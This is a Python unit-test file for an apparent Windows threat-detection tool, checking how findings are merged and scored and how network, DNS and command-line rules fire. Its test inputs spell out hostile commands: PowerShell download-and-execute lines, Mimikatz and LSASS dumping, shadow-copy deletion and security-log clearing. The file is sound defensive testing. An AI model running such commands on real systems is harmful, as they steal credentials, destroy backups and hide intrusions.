# -*- coding: utf-8 -*-
"""threat.py and analyzer.py: how findings are made, merged and scored.

Each test builds its own small input, so what is asserted is the rule, not the demo data.
"""
import os
import random
import string
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from aptguard import analyzer as analyzer_mod, threat, util  # noqa: E402
from aptguard.analyzer import Analyzer, merge_findings  # noqa: E402
from aptguard.collectors import system  # noqa: E402
from aptguard.config import load_config  # noqa: E402
from aptguard.dns import DNSTable  # noqa: E402
from aptguard.geoip import GeoIP  # noqa: E402
from aptguard.intel import IntelStore  # noqa: E402


class FakeGeo(object):
    def __init__(self, foreign=True):
        self.foreign = foreign

    def is_foreign(self, ip):
        return self.foreign


def flow(remote_ip, remote_port, local_ip="10.0.0.2", **kw):
    f = {"remote_ip": remote_ip, "remote_port": remote_port, "local_ip": local_ip, "proto": "TCP",
         "bytes": 20000, "bytes_in": 15000, "bytes_out": 5000, "packets": 40, "tags": [], "ts_samples": [],
         "syn": 1, "rst": 0, "process": "app.exe", "pid": 7, "first_ts": 1000.0}
    f.update(kw)
    return f


class Base(unittest.TestCase):
    def setUp(self):
        self.cfg = load_config(None)
        self.intel = IntelStore(self.cfg, path="/nonexistent", demo=True)
        self.an = Analyzer(self.cfg, self.intel, GeoIP())

    def dns(self):
        return DNSTable()

    def analyze(self, forensics=None, flows=()):
        return self.an.analyze(list(flows), self.dns(), forensics)

    def net(self, flows, geo=None):
        return threat.detect_network(flows, self.dns(), self.intel, geo or FakeGeo(False), self.cfg)

    def titles(self, findings):
        return [f["title"] for f in findings]


# =============================================================== 1 merging findings with one id
class TestMerging(Base):
    PS = [{"pid": 101, "ppid": 1, "name": "powershell.exe", "path": "C:\\Windows\\System32\\powershell.exe",
           "cmdline": "powershell -enc AAAAAAAAAAAA one"},
          {"pid": 202, "ppid": 5, "name": "powershell.exe", "path": "C:\\Windows\\System32\\powershell.exe",
           "cmdline": "powershell -enc BBBBBBBBBBBB two"}]

    def test_two_processes_with_one_name_stay_one_finding_with_both_actions(self):
        res = self.analyze({"processes": self.PS})
        fs = [f for f in res["findings"] if "编码/下载执行" in f["title"]]
        self.assertEqual(len(fs), 1)
        self.assertEqual(sorted(a["params"]["pid"] for a in fs[0]["actions"]), [101, 202])
        self.assertEqual(sorted(a["desc"] for a in fs[0]["actions"]),
                         ["结束进程树(PID 101)", "结束进程树(PID 202)"])
        text = "\n".join(fs[0]["evidence"])
        self.assertIn("one", text)
        self.assertIn("two", text)
        self.assertEqual(fs[0]["merged"], 2)
        self.assertEqual(sorted(fs[0]["intel"]["pids"]), [1, 5, 101, 202])

    def test_the_merge_keeps_the_worst_severity_and_the_earliest_time_and_no_duplicate_actions(self):
        a = threat.finding("low", "t", {}, "d", ["e1"], "r", "system", {"primary": "p", "ips": ["1.1.1.1"]},
                           [{"type": "x", "params": {"k": 1}}], 500.0)
        b = threat.finding("high", "t", {}, "d", ["e1", "e2"], "r", "system", {"primary": "p", "ips": ["2.2.2.2"]},
                           [{"type": "x", "params": {"k": 1}}, {"type": "x", "params": {"k": 2}}], 100.0)
        merge_findings(a, b)
        self.assertEqual(a["severity"], "high")
        self.assertEqual(a["time"], 100.0)
        self.assertEqual(a["evidence"], ["e1", "e2"])
        self.assertEqual([x["params"]["k"] for x in a["actions"]], [1, 2])
        self.assertEqual(a["intel"]["ips"], ["1.1.1.1", "2.2.2.2"])

    def test_the_merged_evidence_is_capped(self):
        base = threat.finding("low", "t", {}, "d", [], "r", "system", {"primary": "p"})
        for i in range(100):
            merge_findings(base, threat.finding("low", "t", {}, "d", ["line %d" % i], "r", "system", {"primary": "p"}))
        self.assertEqual(len(base["evidence"]), analyzer_mod.MAX_MERGED_EVIDENCE)

    def test_findings_with_different_ids_are_not_touched(self):
        res = self.analyze({"processes": [dict(self.PS[0], name="a.exe"), dict(self.PS[1], name="b.exe")]})
        self.assertEqual(len([f for f in res["findings"] if "编码/下载执行" in f["title"]]), 2)


# =============================================================== 2 risk score
class TestRisk(Base):
    def run_keys(self, n):
        return {"run_keys": [{"hive": "HKCU", "path": "P", "location": "HKCU\\Run", "name": "App%d" % i,
                              "value": "C:\\Program Files\\App%d\\a.exe" % i} for i in range(n)]}

    def test_many_ordinary_autostart_entries_are_not_critical(self):
        res = self.analyze(self.run_keys(30))
        self.assertEqual(res["risk"]["severity_counts"]["medium"], 30)       # all of them are still listed
        self.assertEqual(res["risk"]["level"], "medium")
        self.assertEqual(res["risk"]["score"], 18)                           # 6 counted x 3

    def test_a_single_critical_finding_still_makes_it_critical(self):
        res = self.analyze({"processes": [{"pid": 1, "name": "x.exe", "cmdline": "mimikatz sekurlsa::logonpasswords"}]})
        self.assertEqual(res["risk"]["level"], "critical")

    def test_adding_more_of_one_severity_stops_raising_the_score_at_the_cap(self):
        s = lambda n: self.an._risk([{"severity": "high"}] * n, [])["score"]
        self.assertEqual(s(8), s(40))
        self.assertGreater(s(8), s(2))

    def test_the_score_never_exceeds_100_and_counts_are_complete(self):
        r = self.an._risk([{"severity": "critical"}] * 50 + [{"severity": "high"}] * 50, [])
        self.assertEqual(r["score"], 100)
        self.assertEqual(r["severity_counts"]["critical"], 50)

    def test_no_findings_is_info(self):
        self.assertEqual(self.an._risk([], [])["level"], "info")


# =============================================================== 3 a bad record must not stop the rest
class TestIsolation(Base):
    def test_a_null_field_loses_only_its_own_rule(self):
        res = self.analyze({"run_keys": None, "processes": [
            {"pid": 1, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]})
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))
        self.assertFalse(any(f["source"] == "internal" for f in res["findings"]))     # nothing crashed

    def test_fields_of_the_wrong_type_are_treated_as_empty(self):
        res = self.analyze({"run_keys": "oops", "startup_folder": 5, "services": {"a": 1}, "wmi": [1, 2],
                            "lsa": {"security_packages": "kerberos"}, "events_summary": None, "winlogon": None})
        self.assertEqual([f for f in res["findings"] if f["source"] == "internal"], [])

    def test_a_malformed_process_record_is_reported_and_the_others_are_still_checked(self):
        forensics = {"processes": [None, 5, {"pid": 2, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]}
        res = self.analyze(forensics)
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))

    def test_a_process_record_with_wrongly_typed_fields_is_still_handled(self):
        forensics = {"processes": [{"pid": 9, "name": 12345, "path": 5, "cmdline": ["a"], "parent": 7},
                                   {"pid": 2, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]}
        res = self.analyze(forensics)
        self.assertEqual([f for f in res["findings"] if f["source"] == "internal"], [])
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))

    def test_a_crash_while_checking_one_process_is_reported_and_the_others_are_still_checked(self):
        orig = self.intel.match_process

        def match(name):
            if name == "boom.exe":
                raise RuntimeError("intel exploded")
            return orig(name)
        self.intel.match_process = match
        forensics = {"processes": [{"pid": 9, "name": "boom.exe", "path": "C:\\x.exe"},
                                   {"pid": 2, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]}
        res = self.analyze(forensics)
        errs = [f for f in res["findings"] if f["source"] == "internal"]
        self.assertEqual(len(errs), 1)
        self.assertIn("进程 9", errs[0]["title"])
        self.assertIn("intel exploded", "\n".join(errs[0]["evidence"]))
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))

    def test_a_crash_inside_the_behaviour_or_memory_rules_costs_only_that_process(self):
        orig = threat._kill_action

        def kill(p):
            if p.get("pid") == 9:
                raise RuntimeError("no action for you")
            return orig(p)
        threat._kill_action = kill
        try:
            res = self.analyze({"processes": [
                {"pid": 9, "name": "a.exe", "cmdline": "mimikatz sekurlsa"},
                {"pid": 2, "name": "b.exe", "cmdline": "mimikatz sekurlsa"}]})
        finally:
            threat._kill_action = orig
        titles = [f["title"] for f in res["findings"]]
        self.assertIn("检测规则出错: 进程 9", titles)
        mimi = [f for f in res["findings"] if "Mimikatz" in f["title"]]
        self.assertEqual([a["params"]["pid"] for f in mimi for a in f["actions"]], [2])

    def test_a_rule_group_that_crashes_becomes_a_visible_finding(self):
        orig = threat._hosts_findings
        threat._hosts_findings = lambda f, out: (_ for _ in ()).throw(RuntimeError("boom"))
        try:
            res = self.analyze({"processes": [{"pid": 2, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]})
        finally:
            threat._hosts_findings = orig
        errs = [f for f in res["findings"] if f["source"] == "internal"]
        self.assertEqual(len(errs), 1)
        self.assertIn("hosts_findings", errs[0]["title"])
        self.assertIn("boom", "\n".join(errs[0]["evidence"]))
        self.assertEqual(errs[0]["severity"], "low")
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))     # the rest ran

    def test_a_whole_detector_family_that_crashes_does_not_take_the_analysis_down(self):
        orig = threat.detect_network
        threat.detect_network = lambda *a, **k: (_ for _ in ()).throw(ValueError("net broke"))
        try:
            res = self.analyze({"processes": [{"pid": 2, "name": "x.exe", "cmdline": "mimikatz sekurlsa"}]})
        finally:
            threat.detect_network = orig
        self.assertTrue(any(f["title"] == "检测规则出错: 网络检测" for f in res["findings"]))
        self.assertTrue(any("Mimikatz" in f["title"] for f in res["findings"]))
        self.assertIn("risk", res)

    def test_the_helpers(self):
        self.assertEqual(threat._rows({"a": [{"x": 1}, 3, None]}, "a"), [{"x": 1}])
        self.assertEqual(threat._rows({"a": None}, "a"), [])
        self.assertEqual(threat._rows(None, "a"), [])
        self.assertEqual(threat._strings({"a": ["k", 1, None, {}]}, "a"), ["k", 1])


# =============================================================== 4 ports
class TestBackdoorPorts(Base):
    def titles_for(self, ip, port):
        fs = [f for f in self.net([flow(ip, port)]) if "后门端口" in f["title"]]
        return [f["severity"] for f in fs]

    def test_an_internal_web_app_on_8081_is_not_a_finding(self):
        for port in (8081, 9001, 5555):
            self.assertEqual(self.titles_for("10.1.1.9", port), [], port)

    def test_a_reverse_shell_port_on_an_internal_host_is_medium(self):
        self.assertEqual(self.titles_for("192.168.4.4", 4444), ["medium"])
        self.assertEqual(self.titles_for("127.0.0.1", 31337), ["medium"])

    def test_an_ambiguous_port_on_the_internet_is_medium(self):
        for port in (8081, 9001, 5555):
            self.assertEqual(self.titles_for("203.0.113.9", port), ["medium"], port)

    def test_a_reverse_shell_port_on_the_internet_is_high(self):
        for port in (4444, 6667, 31337, 12345):
            self.assertEqual(self.titles_for("203.0.113.9", port), ["high"], port)

    def test_mining_ports_are_only_checked_toward_the_internet(self):
        mining = lambda ip: [f for f in self.net([flow(ip, 3333)]) if "矿池" in f["title"]]
        self.assertEqual(mining("10.1.1.9"), [])
        self.assertEqual(len(mining("203.0.113.9")), 1)


# =============================================================== 5 scan
class TestPortScan(Base):
    DC = (53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985, 9389, 49152, 49153, 49154)

    def scans(self, flows):
        return [f for f in self.net(flows) if "纵向扫描" in f["title"]]

    def test_a_server_with_real_traffic_on_many_service_ports_is_not_a_scan(self):
        self.assertEqual(self.scans([flow("203.0.113.77", p) for p in self.DC]), [])

    def test_probes_that_carry_nothing_are_a_scan(self):
        probes = [flow("203.0.113.77", p, bytes=60, bytes_in=0, bytes_out=60, packets=1, rst=1) for p in range(20, 60)]
        fs = self.scans(probes)
        self.assertEqual(len(fs), 1)
        self.assertIn("SYN 半开", fs[0]["title"])

    def test_small_exchanges_count_as_probes_too(self):
        tiny = [flow("203.0.113.77", p, bytes=300, bytes_in=100, bytes_out=200, packets=3) for p in range(100, 130)]
        self.assertEqual(len(self.scans(tiny)), 1)

    def test_a_few_probes_among_real_traffic_are_not_enough(self):
        mixed = [flow("203.0.113.77", p) for p in self.DC] + \
                [flow("203.0.113.77", p, bytes=60, bytes_in=0, packets=1) for p in range(7000, 7005)]
        self.assertEqual(self.scans(mixed), [])

    def test_the_probe_size_is_configurable(self):
        self.cfg["analysis"]["scan_probe_max_bytes"] = 50000
        self.assertEqual(len(self.scans([flow("203.0.113.77", p) for p in self.DC])), 1)


# =============================================================== 6 heartbeat
class TestHeartbeatSeverity(Base):
    def beacon(self):
        return [flow("203.0.113.66", 443, ts_samples=[1000.0 + 60 * i for i in range(12)])]

    def hb(self, foreign):
        return [f for f in self.net(self.beacon(), FakeGeo(foreign)) if "心跳" in f["title"]]

    def test_toward_a_foreign_address_it_is_high_not_critical(self):
        self.assertEqual([f["severity"] for f in self.hb(True)], ["high"])

    def test_toward_a_domestic_or_unknown_address_it_is_medium(self):
        self.assertEqual([f["severity"] for f in self.hb(False)], ["medium"])

    def test_one_regular_poll_alone_does_not_make_the_whole_report_critical(self):
        res = self.an.analyze(self.beacon(), self.dns(), None)
        self.assertNotEqual(res["risk"]["level"], "critical")

    def test_with_an_ioc_hit_on_the_same_address_it_is_critical(self):
        self.intel.add("ip", "203.0.113.66", {"source": "test"})
        fs = self.net(self.beacon(), FakeGeo(True))
        self.assertIn("critical", [f["severity"] for f in fs])


# =============================================================== 7 lateral movement
class TestLateralMovement(Base):
    def lateral(self, flows):
        return [f for f in self.net(flows) if "横向" in f["title"]]

    def hosts(self, n, gap, start=1000.0, prefix="192.168.1."):
        return [flow("%s%d" % (prefix, 100 + i), 445, first_ts=start + i * gap) for i in range(n)]

    def test_many_lan_hosts_in_a_short_time_is_flagged(self):
        fs = self.lateral(self.hosts(25, 1.0))
        self.assertEqual(len(fs), 1)
        self.assertIn("25", "\n".join(fs[0]["evidence"]))

    def test_the_same_hosts_spread_over_a_day_are_not(self):
        self.assertEqual(self.lateral(self.hosts(25, 3600.0)), [])

    def test_the_window_is_configurable(self):
        self.cfg["analysis"]["lateral_window"] = 7200
        self.assertEqual(len(self.lateral(self.hosts(25, 200.0))), 1)

    def test_multicast_link_local_and_loopback_do_not_count_as_lan_hosts(self):
        noise = [flow("224.0.0.%d" % i, 5353, first_ts=1000.0 + i) for i in range(1, 15)] + \
                [flow("169.254.1.%d" % i, 80, first_ts=1000.0 + i) for i in range(1, 15)] + \
                [flow("127.0.0.%d" % i, 80, first_ts=1000.0 + i) for i in range(1, 15)]
        self.assertEqual(self.lateral(noise), [])

    def test_public_addresses_do_not_count(self):
        self.assertEqual(self.lateral(self.hosts(25, 1.0, prefix="203.0.113.")), [])

    def test_a_capture_without_timestamps_falls_back_to_the_plain_count_and_says_so(self):
        fl = [flow("192.168.1.%d" % (100 + i), 445, first_ts=None) for i in range(25)]
        fs = self.lateral(fl)
        self.assertEqual(len(fs), 1)
        self.assertIn("没有时间信息", fs[0]["description"])

    def test_the_sliding_window_finds_the_busiest_stretch(self):
        seen = [(1000.0 + i, "h%d" % i) for i in range(5)] + [(9000.0 + i, "g%d" % i) for i in range(12)]
        self.assertEqual(threat._peak_distinct(seen, 60), (12, 9000.0))
        self.assertEqual(threat._peak_distinct([], 60), (0, None))
        self.assertEqual(threat._peak_distinct([(None, "a"), (None, "b"), (None, "a")], 60), (2, None))
        # the same host again and again is still one host
        self.assertEqual(threat._peak_distinct([(1000.0 + i, "same") for i in range(30)], 600)[0], 1)


# =============================================================== 8 flows are not changed twice
class TestFlowsAreAnnotatedOnce(Base):
    def test_analysing_the_same_flows_twice_adds_the_tag_once(self):
        self.intel.add("ip", "203.0.113.50", {"source": "t"})
        fl = [flow("203.0.113.50", 443)]
        self.an.analyze(fl, self.dns(), None)
        self.an.analyze(fl, self.dns(), None)
        self.assertEqual(fl[0]["tags"], ["ioc"])
        self.assertTrue(fl[0]["ioc"])


# =============================================================== 9 loaded modules
MODS = ('"Id","FileName"\r\n"10","C:\\Users\\bob\\AppData\\Local\\Temp\\a\\app.exe"\r\n'
        '"10","C:\\Users\\bob\\AppData\\Local\\Temp\\a\\version.dll"\r\n"10","C:\\Windows\\System32\\ntdll.dll"\r\n'
        '"x","C:\\bad.dll"\r\n"11",""\r\n')


class TestLoadedModules(Base):
    def setUp(self):
        super().setUp()
        self.old = system._run_ps
        self.addCleanup(setattr, system, "_run_ps", self.old)

    def rows(self):
        return [{"pid": 10, "name": "app.exe", "path": "C:\\Users\\bob\\AppData\\Local\\Temp\\a\\app.exe"},
                {"pid": 20, "name": "explorer.exe", "path": "C:\\Windows\\explorer.exe"},
                {"pid": 30, "name": "tool.exe", "path": "C:\\Users\\Public\\tool.exe"}]

    def test_the_csv_is_parsed_and_junk_rows_are_ignored(self):
        self.assertEqual(system.parse_module_csv(MODS),
                         {10: ["C:\\Users\\bob\\AppData\\Local\\Temp\\a\\app.exe",
                               "C:\\Users\\bob\\AppData\\Local\\Temp\\a\\version.dll",
                               "C:\\Windows\\System32\\ntdll.dll"]})
        self.assertEqual(system.parse_module_csv(""), {})

    def test_only_processes_in_writable_folders_are_asked_about(self):
        asked = []
        system._run_ps = lambda script, timeout=40: (asked.append(script) or (0, MODS, ""))
        rows = self.rows()
        system._attach_modules(rows)
        self.assertEqual(len(asked), 1)
        self.assertIn("-Id 10,30", asked[0])
        self.assertIn("loaded_modules", rows[0])
        self.assertNotIn("loaded_modules", rows[1])         # explorer.exe: not asked, not listed
        self.assertNotIn("loaded_modules", rows[2])         # asked, but nothing came back

    def test_nothing_is_run_when_no_process_qualifies(self):
        system._run_ps = lambda *a, **k: self.fail("PowerShell should not be started")
        system._attach_modules([{"pid": 20, "name": "explorer.exe", "path": "C:\\Windows\\explorer.exe"}])

    def test_the_number_of_processes_asked_about_is_capped(self):
        asked = []
        system._run_ps = lambda script, timeout=40: (asked.append(script) or (0, "", ""))
        many = [{"pid": 1000 + i, "name": "a.exe", "path": "C:\\Users\\x\\AppData\\Local\\Temp\\a%d.exe" % i}
                for i in range(200)]
        system._attach_modules(many)
        self.assertEqual(asked[0].count(",") + 1, system.MODULE_SCAN_MAX_PROCS)

    def test_a_failure_leaves_the_processes_as_they_were(self):
        def boom(script, timeout=40):
            raise OSError("no powershell")
        system._run_ps = boom
        rows = self.rows()
        system._attach_modules(rows)
        self.assertTrue(all("loaded_modules" not in r for r in rows))
        system._run_ps = lambda script, timeout=40: (1, "", "denied")
        system._attach_modules(rows)
        self.assertTrue(all("loaded_modules" not in r for r in rows))

    def test_a_failed_command_that_still_printed_something_is_not_trusted(self):
        system._run_ps = lambda script, timeout=40: (1, MODS, "partial")
        rows = self.rows()
        system._attach_modules(rows)
        self.assertTrue(all("loaded_modules" not in r for r in rows))

    def test_process_collection_attaches_the_modules(self):
        old_rc = system._run_rc
        self.addCleanup(setattr, system, "_run_rc", old_rc)
        wmic = ("Node,CommandLine,Name,ParentProcessId,ProcessId,ExecutablePath\r\n"
                "PC,app.exe,app.exe,1,10,C:\\Users\\bob\\AppData\\Local\\Temp\\a\\app.exe\r\n"
                "PC,explorer.exe,explorer.exe,1,20,C:\\Windows\\explorer.exe\r\n")
        system._run_rc = lambda args, timeout=20: (0, wmic, "")
        system._run_ps = lambda script, timeout=40: (0, MODS, "")
        rows = {r["name"]: r for r in system._processes()}
        self.assertEqual(len(rows["app.exe"]["loaded_modules"]), 3)
        self.assertNotIn("loaded_modules", rows["explorer.exe"])

    def test_with_modules_present_the_side_load_rule_fires(self):
        system._run_ps = lambda script, timeout=40: (0, MODS, "")
        rows = self.rows()
        system._attach_modules(rows)
        res = self.analyze({"processes": rows})
        side = [f for f in res["findings"] if "侧加载" in f["title"]]
        self.assertEqual(len(side), 1)
        self.assertIn("version.dll", "\n".join(side[0]["evidence"]))


# =============================================================== 10 command-line rules
class TestCommandLineRules(Base):
    def titles_of(self, cmd, name="proc.exe"):
        res = self.analyze({"processes": [{"pid": 5, "ppid": 1, "name": name, "path": "C:\\x\\" + name,
                                           "cmdline": cmd}]})
        return [f["title"] for f in res["findings"]]

    def test_one_routine_command_is_not_recon(self):
        for cmd in ("systeminfo", "C:\\Windows\\System32\\systeminfo.exe /fo csv", "ipconfig /all", "arp -a",
                    "whoami /all", "quser", "net localgroup administrators"):
            self.assertNotIn("疑似主机/域/账户枚举", self.titles_of(cmd), cmd)

    def test_a_chain_of_routine_commands_is_recon(self):
        self.assertIn("疑似主机/域/账户枚举", self.titles_of("cmd /c whoami /all & systeminfo & ipconfig /all"))
        self.assertIn("疑似主机/域/账户枚举", self.titles_of("cmd /c quser && arp -a"))

    def test_the_offensive_looking_ones_count_alone(self):
        for cmd in ("adfind.exe -f objectcategory=person", "nltest /domain_trusts", "net group /domain",
                    'net group "domain admins" /domain', "dsquery * -limit 0"):
            self.assertIn("疑似主机/域/账户枚举", self.titles_of(cmd), cmd)

    def test_a_keyword_inside_a_longer_word_does_not_match(self):
        for cmd in ("C:\\tools\\nquser.exe & systeminfo", "arp -all & systeminfo", "mysysteminfo2 & quser",
                    "unadfinder.exe", "C:\\x\\mimikatzlike.txt viewer"):
            names = self.titles_of(cmd)
            self.assertNotIn("疑似主机/域/账户枚举", names, cmd)
        self.assertNotIn("疑似凭据转储(Mimikatz 特征)", self.titles_of("notepad C:\\x\\mimikatzlike.txt"))

    def test_encoded_powershell_needs_a_powershell_host_and_a_payload(self):
        enc = "疑似编码/下载执行"
        self.assertIn(enc, self.titles_of("powershell.exe -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AA=="))
        self.assertIn(enc, self.titles_of("pwsh -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA=="))
        self.assertNotIn(enc, self.titles_of("tool.exe -enc"))                          # no payload
        self.assertNotIn(enc, self.titles_of("tool.exe -enc SQBFAFgAIAAoAE4AZQB3AA=="))  # payload, but no PowerShell
        self.assertNotIn(enc, self.titles_of("powershell -e foo"))                      # payload too short to be one
        self.assertNotIn(enc, self.titles_of("gpg --enc SQBFAFgAIAAoAE4AZQB3AA=="))      # not PowerShell
        self.assertNotIn(enc, self.titles_of("powershell -File run.ps1 -encoding utf8"))

    def test_downloading_alone_is_low_and_downloading_then_running_is_high(self):
        sev = lambda cmd: {f["title"]: f["severity"] for f in self.analyze({"processes": [
            {"pid": 5, "ppid": 1, "name": "p.exe", "path": "C:\\x\\p.exe", "cmdline": cmd}]})["findings"]}
        alone = sev("powershell Invoke-WebRequest https://example.com/a.zip -OutFile a.zip")
        self.assertEqual(alone.get("命令行含下载调用(单独出现常见于正常脚本)"), "low")
        self.assertNotIn("疑似编码/下载执行", alone)
        both = sev("powershell -c \"iex (iwr https://x.example/a.ps1)\"")
        self.assertEqual(both.get("疑似编码/下载执行"), "high")
        self.assertNotIn("命令行含下载调用(单独出现常见于正常脚本)", both)
        self.assertEqual(sev("powershell IEX ((New-Object Net.WebClient).DownloadString('http://x/a'))")
                         .get("疑似编码/下载执行"), "high")

    def test_the_other_signatures_still_work(self):
        self.assertIn("疑似勒索行为(删除卷影/备份)", self.titles_of("vssadmin delete shadows /all /quiet"))
        self.assertIn("疑似禁用安全防护/清日志", self.titles_of("wevtutil cl Security"))
        self.assertIn("疑似 LSASS 内存转储", self.titles_of("rundll32 comsvcs.dll, MiniDump 600 x.dmp full lsass minidump"))
        self.assertIn("疑似用 ProcDump 转储 LSASS", self.titles_of("procdump -ma lsass.exe l.dmp"))

    def test_keyword_regex_shapes(self):
        rx = threat._kw_regex("arp -a")
        self.assertTrue(rx.search("run arp   -a now"))
        self.assertFalse(rx.search("arp -all"))
        self.assertTrue(threat._kw_regex("net group /domain").search("net group /domain"))


# =============================================================== 11 shortcuts and 12 leftovers
class TestStartupShortcuts(Base):
    def sev(self, name):
        item = {"name": name, "path": "C:\\Users\\bob\\Startup\\" + name, "owner": "bob", "sha256": None}
        return [f["severity"] for f in threat.detect_system({"startup_folder": [item]}, self.intel, self.cfg)
                if "启动文件夹" in f["title"]]

    def test_programs_and_scripts_are_medium_shortcuts_are_low(self):
        for n in ("x.exe", "x.BAT", "x.vbs", "x.ps1", "x.hta"):
            self.assertEqual(self.sev(n), ["medium"], n)
        for n in ("Teams.lnk", "site.url"):
            self.assertEqual(self.sev(n), ["low"], n)
        self.assertEqual(self.sev("notes.txt"), [])

    def test_a_shortcut_finding_says_the_target_was_not_read(self):
        item = {"name": "a.lnk", "path": "C:\\s\\a.lnk"}
        f = next(x for x in threat.detect_system({"startup_folder": [item]}, self.intel, self.cfg)
                 if "快捷方式" in x["title"])
        self.assertIn("没有解析", f["description"])


class TestLsaAction(Base):
    def test_no_button_that_can_only_fail(self):
        fs = threat.detect_system({"lsa": {"security_packages": ["kerberos", "evilssp"],
                                           "notification_packages": ["scecli"]}}, self.intel, self.cfg)
        ssp = [f for f in fs if "SSP" in f["title"]]
        self.assertEqual(len(ssp), 1)
        self.assertEqual(ssp[0]["actions"], [])
        self.assertIn("手动", ssp[0]["recommendation"])


class TestManySubdomains(Base):
    @staticmethod
    def rand_label(rng, n=14):
        return "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(n))

    def table(self, parent, count, readable=False):
        rng = random.Random(7)
        d = DNSTable()
        for i in range(count):
            label = ("host%d" % i) if readable else self.rand_label(rng)
            d.add_query("%s.%s" % (label, parent), 1)
        return d

    def found(self, dns):
        return [f for f in threat.detect_dns(dns, self.intel, self.cfg) if "大量随机子域" in f["title"]]

    def test_many_random_subdomains_under_one_parent_are_flagged(self):
        fs = self.found(self.table("evil.example", 150))
        self.assertEqual(len(fs), 1)
        self.assertEqual(fs[0]["intel"]["primary"], "evil.example")
        self.assertIn("150", "\n".join(fs[0]["evidence"]))

    def test_below_the_threshold_nothing(self):
        self.assertEqual(self.found(self.table("evil.example", 40)), [])

    def test_readable_names_are_not_random_looking(self):
        self.assertEqual(self.found(self.table("corp.example", 300, readable=True)), [])

    def test_cdn_and_telemetry_parents_are_excluded_and_the_list_is_configurable(self):
        self.assertEqual(self.found(self.table("cloudfront.net", 300)), [])
        self.assertEqual(self.found(self.table("sub.cloudfront.net", 300)), [])      # a child of an excluded parent
        self.assertEqual(len(self.found(self.table("notcloudfront.net", 300))), 1)    # not a child
        self.cfg["analysis"]["dns_subdomain_exclude"] = ["svc.corp.example"]
        self.assertEqual(self.found(self.table("svc.corp.example", 300)), [])        # a deeper name can be excluded alone
        self.assertEqual(len(self.found(self.table("other.corp.example", 300))), 1)
        self.cfg["analysis"]["dns_subdomain_exclude"] = ["evil.example"]
        self.assertEqual(self.found(self.table("evil.example", 150)), [])

    def test_the_threshold_is_configurable(self):
        self.cfg["analysis"]["dns_many_subdomains"] = 20
        self.assertEqual(len(self.found(self.table("evil.example", 30))), 1)

    def test_two_label_names_have_no_subdomain(self):
        d = DNSTable()
        for i in range(200):
            d.add_query("%s.example" % self.rand_label(random.Random(i)), 1)
        self.assertEqual(self.found(d), [])


class TestLocalAddressHelpers(unittest.TestCase):
    def test_lan_and_local(self):
        for ip in ("10.0.0.1", "172.16.9.9", "192.168.1.1", "100.64.0.1", "fd00::1"):
            self.assertTrue(util.is_lan_ip(ip), ip)
            self.assertTrue(util.is_local_ip(ip), ip)
        for ip in ("127.0.0.1", "169.254.5.5", "224.0.0.251", "0.0.0.0", "::1", "fe80::1"):
            self.assertFalse(util.is_lan_ip(ip), ip)
            self.assertTrue(util.is_local_ip(ip), ip)
        for ip in ("203.0.113.5", "8.8.8.8", "198.51.100.1", "2001:db8::1", "not an ip", ""):
            self.assertFalse(util.is_lan_ip(ip), ip)
            self.assertFalse(util.is_local_ip(ip), ip)


if __name__ == "__main__":
    unittest.main(verbosity=2)
